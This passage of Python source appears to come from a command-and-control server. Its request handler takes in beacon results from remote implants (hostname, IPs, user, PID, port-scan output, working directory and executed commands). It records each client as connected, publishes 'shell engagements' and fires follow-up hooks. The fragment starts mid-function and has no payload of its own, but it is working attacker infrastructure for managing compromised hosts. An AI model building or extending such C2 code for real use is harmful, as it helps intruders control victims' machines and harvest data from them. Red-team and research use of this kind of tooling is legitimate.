                writer.writerow(safe_data)

            record = {
                "client_id": sanitized_client_id,
                "output": output,
                "client": client,
                "pid": pid,
                "hostname": hostname,
                "ips": ips,
                "user": user,
                "discovered_ips": discovered_ips,
                "result_portscan": result_portscan,
                "result_pwd": result_pwd,
                "command": command,
                "timestamp": rt.now_fn(),
            }
            rt.results[sanitized_client_id] = record
            prior_records = rt.store.read_records(sanitized_client_id, limit=1)
            first_result = not prior_records
            rt.store.append_record(record)

            logging.info(f"Received output from {sanitized_client_id}: {output[:100]} Platform: {client}")
            rt.connected_clients.add(sanitized_client_id)
            logging.info(f"Client {sanitized_client_id} registered as connected")

            try:
                publish_shell_engagement(
                    rt,
                    str(sanitized_client_id),
                    str(ips).split(",")[0].strip().strip("[]'\""),
                    str(hostname),
                    str(user),
                    str(client),
                )
            except Exception:
                pass

            try:
                primary_ip = extract_first_ip(str(ips) if ips else "") or str(hostname)
                run_conditional_hooks(
                    rt,
                    sanitized_client_id,
                    primary_ip,
                    hostname,
                    user,
                    client,
                    command,
                    output,
                    result_pwd,
                    result_portscan,
                    discovered_ips,
                    first_result,
                )
            except Exception as exc:
                logging.debug("[hooks] fire failed: %s", exc)

            try:
                ingest_beacon_output(
                    rt,
                    str(ips),
                    str(hostname),
                    str(command),
                    str(output),
                    str(user),
                    str(data.get("client", "")),
                )
            except Exception:
                pass

            return jsonify({"status": "success", "Platform": client}), 200

        except OSError:
            if rt.config.enable_c2_debug:
                rt.debug_log.info("[ERROR] File operation error")
            return jsonify({"status": "error", "message": "File operation error"}), 500

    except json.JSONDecodeError:
        if rt.config.enable_c2_debug:
            rt.debug_log.info("[ERROR] Invalid JSON received")
        return jsonify({"status": "error", "message": "Invalid JSON"}), 400
    except Exception:
        rt.debug_log.exception("Unexpected error in handler")
        return jsonify({"status": "error", "message": "Internal server error"}), 500
